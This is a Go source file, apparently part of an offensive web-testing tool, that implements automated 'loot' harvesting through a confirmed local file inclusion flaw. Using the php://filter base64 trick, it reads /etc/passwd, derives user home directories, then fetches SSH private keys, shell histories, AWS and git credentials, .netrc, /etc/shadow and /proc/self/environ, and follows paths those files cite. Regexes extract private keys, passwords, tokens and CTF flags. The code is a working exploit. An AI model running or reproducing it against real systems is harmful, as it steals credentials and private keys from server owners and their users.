package main

import (
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
)

type colheita struct {
	ctx     context.Context
	cli     *http.Client
	req     *pedido
	pt      ponto
	prefixo string
	filtro  bool
	base    oraculo
	max     int64
	lim     *limitador
	threads int

	mu    sync.Mutex
	lidos map[string]string
	reqs  int
}

const tetoColheita = 400

func (c *colheita) valorPara(caminho string) string {
	rel := strings.TrimPrefix(caminho, "/")
	var bruto string
	switch {
	case c.prefixo == "" || c.prefixo == "/":
		bruto = "/" + rel
	default:
		bruto = c.prefixo + rel
	}
	if c.filtro {
		return "php://filter/convert.base64-encode/resource=" + bruto
	}
	return bruto
}

func (c *colheita) ler(caminho string) (string, bool) {
	c.mu.Lock()
	if s, ja := c.lidos[caminho]; ja {
		c.mu.Unlock()
		return s, s != ""
	}
	if c.reqs >= tetoColheita {
		c.mu.Unlock()
		return "", false
	}
	c.reqs++
	c.lidos[caminho] = ""
	c.mu.Unlock()

	r, err := c.req.Montar(c.pt, c.valorPara(caminho))
	if err != nil {
		return "", false
	}
	if c.lim.esperar(c.ctx) != nil {
		return "", false
	}
	resp, err := c.cli.Do(r.WithContext(c.ctx))
	if err != nil {
		return "", false
	}
	defer resp.Body.Close()
	c.lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, c.max))
	corpo := string(b)

	if c.filtro {
		if dec, ok := decodificarFiltro(corpo); ok {
			corpo = dec
		}
	}
	if strings.TrimSpace(corpo) == "" {
		return "", false
	}
	if dif, _ := c.base.difere(resp.StatusCode, len(corpo), corpo); !dif {
		return "", false
	}
	c.mu.Lock()
	c.lidos[caminho] = corpo
	c.mu.Unlock()
	return corpo, true
}

func decodificarFiltro(corpo string) (string, bool) {
	s := strings.TrimSpace(corpo)
	if len(s) < 8 || strings.ContainsAny(s, "<>") {
		return "", false
	}
	s = strings.Join(strings.Fields(s), "")
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil || len(b) == 0 {
		return "", false
	}
	return string(b), true
}

type usuario struct {
	Nome string
	UID  int
	Home string
}

func usuariosDe(passwd string) []usuario {
	var out []usuario
	visto := map[string]bool{}
	for _, l := range strings.Split(passwd, "\n") {
		campos := strings.Split(strings.TrimSpace(l), ":")
		if len(campos) < 6 {
			continue
		}
		uid, err := strconv.Atoi(campos[2])
		if err != nil {
			continue
		}
		home := strings.TrimRight(campos[5], "/")
		if home == "" || visto[home] {
			continue
		}
		switch {
		case uid == 0:
		case uid >= 1000 && uid < 65534:
		default:
			continue
		}
		if home == "/nonexistent" || home == "/" || home == "/bin" ||
			home == "/usr/sbin" || home == "/dev" || home == "/proc" {
			continue
		}
		visto[home] = true
		out = append(out, usuario{Nome: campos[0], UID: uid, Home: home})
	}
	return out
}

func arquivosDoUsuario(home string) []string {
	nomes := []string{
		".bash_history", ".zsh_history", ".sh_history", ".ash_history",
		".mysql_history", ".psql_history", ".python_history", ".node_repl_history",
		".viminfo", ".lesshst",
		".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/authorized_keys", ".ssh/config",
		".bashrc", ".profile", ".bash_profile", ".zshrc",
		".aws/credentials", ".git-credentials", ".netrc", ".my.cnf", ".env",
		"user.txt", "flag.txt", "local.txt",
	}
	out := make([]string, 0, len(nomes))
	for _, n := range nomes {
		out = append(out, home+"/"+n)
	}
	return out
}

var arquivosDoSistema = []string{
	"/etc/shadow",
	"/etc/crontab",
	"/etc/hostname",
	"/etc/os-release",
	"/proc/self/environ",
	"/proc/self/cmdline",
	"/proc/version",
	"/etc/nginx/sites-enabled/default",
	"/etc/nginx/nginx.conf",
	"/etc/apache2/sites-enabled/000-default.conf",
	"/var/spool/cron/crontabs/root",
	"/var/log/nginx/error.log",
	"/var/log/apache2/error.log",
	"/flag.txt",
	"/flag",
	"/root/flag.txt",
}

var reCitado = regexp.MustCompile(`(?:^|[\s'"` + "`" + `=(<>|;&])(/(?:[A-Za-z0-9._+\-]+/)*[A-Za-z0-9._+\-]+)`)

var ruidoDeCaminho = []string{
	"/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/", "/usr/lib/", "/lib/",
	"/usr/share/", "/dev/", "/sys/", "/usr/local/bin/", "/usr/local/sbin/",
}

func caminhosCitados(corpo string) []string {
	visto := map[string]bool{}
	var out []string
	for _, m := range reCitado.FindAllStringSubmatch(corpo, 400) {
		p := m[1]
		if len(p) < 6 || len(p) > 200 || visto[p] {
			continue
		}
		if strings.HasSuffix(p, "/") {
			continue
		}
		ruim := false
		for _, r := range ruidoDeCaminho {
			if strings.HasPrefix(p, r) {
				ruim = true
				break
			}
		}
		if ruim {
			continue
		}
		visto[p] = true
		out = append(out, p)
	}
	sort.Strings(out)
	return out
}

var (
	reFlag  = regexp.MustCompile(`(?i)\b(?:crowsec|cs|flag|ctf|htb|key|lab)\{[^}\r\n]{3,160}\}`)
	reChave = regexp.MustCompile(`-----BEGIN [A-Z ]*PRIVATE KEY-----`)
	reSenha = regexp.MustCompile(`(?i)^[^\r\n]{0,80}?\b(pass(word)?|senha|secret|api[_-]?key|token|db_pass\w*)\b\s*[:=]\s*["']?([^\s"'#]{3,80})`)
)

func segredosEm(caminho, corpo string) []evt {
	var out []evt
	if m := reFlag.FindString(corpo); m != "" {
		out = append(out, evt{
			"ftype": "lfi-flag", "sev": "crit",
			"title":  "flag lida por LFI em " + caminho,
			"detail": fmt.Sprintf("o arquivo %s contém %s", caminho, m),
		})
	}
	if reChave.MatchString(corpo) {
		out = append(out, evt{
			"ftype": "lfi-chave-privada", "sev": "crit",
			"title":  "chave privada legível por LFI em " + caminho,
			"detail": "o arquivo " + caminho + " começa com um cabeçalho de chave privada PEM",
		})
	}
	for _, l := range strings.Split(corpo, "\n") {
		l = strings.TrimSpace(l)
		if strings.HasPrefix(l, "#") || strings.HasPrefix(l, "//") || len(l) > 200 {
			continue
		}
		if m := reSenha.FindStringSubmatch(l); m != nil {
			out = append(out, evt{
				"ftype": "lfi-credencial", "sev": "high",
				"title":  "credencial legível por LFI em " + caminho,
				"detail": fmt.Sprintf("%s: %s", caminho, cortar(l, 160)),
			})
			break
		}
	}
	return out
}

func melhorParaColheita(confirmados map[string]resultado) (resultado, bool) {
	var qualquer resultado
	achou := false
	for chave, r := range confirmados {
		if strings.HasSuffix(chave, "|candidata") || r.Candidata {
			continue
		}
		if strings.Contains(r.Pay.Valor, "etc/passwd") {
			return r, true
		}
		if !achou {
			qualquer, achou = r, true
		}
	}
	return qualquer, achou
}

func colher(c *colheita) int {
	diga("")
	diga("── colheita (-loot): a LFI passa a ser dirigida pelo que já foi lido ──")

	passwd, ok := c.ler("/etc/passwd")
	if !ok {
		diga("colheita: /etc/passwd não voltou por esta travessia — sem ele não há de onde deduzir.")
		diga("          (o LFI confirmado pode ter sido em outro arquivo; tente -arquivo /etc/passwd)")
		return 0
	}
	usuarios := usuariosDe(passwd)
	nomes := make([]string, 0, len(usuarios))
	for _, u := range usuarios {
		nomes = append(nomes, fmt.Sprintf("%s(%d) %s", u.Nome, u.UID, u.Home))
	}
	diga("  /etc/passwd → %d conta(s) com home real: %s", len(usuarios), strings.Join(nomes, ", "))
	emit("info", evt{"fase": "loot", "usuarios": nomes})
	registrar(c, "/etc/passwd", passwd)

	var alvos []string
	for _, u := range usuarios {
		alvos = append(alvos, arquivosDoUsuario(u.Home)...)
	}
	alvos = append(alvos, arquivosDoSistema...)
	lidos := lerEmParalelo(c, alvos)
	diga("  onda 1 (%d caminho(s) deduzidos do passwd) → %d arquivo(s) lido(s)", len(alvos), len(lidos))

	var citados []string
	visto := map[string]bool{}
	for _, caminho := range lidos {
		c.mu.Lock()
		corpo := c.lidos[caminho]
		c.mu.Unlock()
		if len(corpo) > 65536 || strings.HasPrefix(caminho, "/var/log/") {
			continue
		}
		for _, p := range caminhosCitados(corpo) {
			c.mu.Lock()
			ja := c.lidos[p] != "" || visto[p]
			c.mu.Unlock()
			if ja {
				continue
			}
			visto[p] = true
			citados = append(citados, p)
		}
	}
	if len(citados) > 0 {
		novos := lerEmParalelo(c, citados)
		diga("  onda 2 (%d caminho(s) CITADOS pelos arquivos da onda 1) → %d lido(s)", len(citados), len(novos))
	} else {
		diga("  onda 2: nenhum arquivo da onda 1 citou caminho novo")
	}

	c.mu.Lock()
	total := 0
	for _, v := range c.lidos {
		if v != "" {
			total++
		}
	}
	reqs := c.reqs
	c.mu.Unlock()
	diga("  colheita: %d arquivo(s) lido(s) em %d requisição(ões)", total, reqs)
	if reqs >= tetoColheita {
		diga("  ATENÇÃO: teto de %d requisições atingido — a colheita foi cortada, não esgotada.", tetoColheita)
		emit("info", evt{"fase": "loot", "teto_atingido": true, "teto": tetoColheita})
	}
	return total
}

func lerEmParalelo(c *colheita, alvos []string) []string {
	var (
		wg    sync.WaitGroup
		mu    sync.Mutex
		saida []string
	)
	vagas := make(chan struct{}, c.threads)
	for _, a := range alvos {
		if c.ctx.Err() != nil {
			break
		}
		wg.Add(1)
		vagas <- struct{}{}
		go func(caminho string) {
			defer wg.Done()
			defer func() { <-vagas }()
			corpo, ok := c.ler(caminho)
			if !ok {
				return
			}
			mu.Lock()
			saida = append(saida, caminho)
			mu.Unlock()
			registrar(c, caminho, corpo)
		}(a)
	}
	wg.Wait()
	sort.Strings(saida)
	return saida
}

func registrar(c *colheita, caminho, corpo string) {
	diga("    LIDO %s (%d bytes)", caminho, len(corpo))
	emit("loot", evt{
		"key":     "lfi:" + caminho,
		"preview": primeirasLinhas(corpo, 12),
		"bytes":   len(corpo),
	})
	for _, f := range segredosEm(caminho, corpo) {
		diga("    >>> %s: %s", f["ftype"], f["title"])
		emit("finding", f)
	}
}
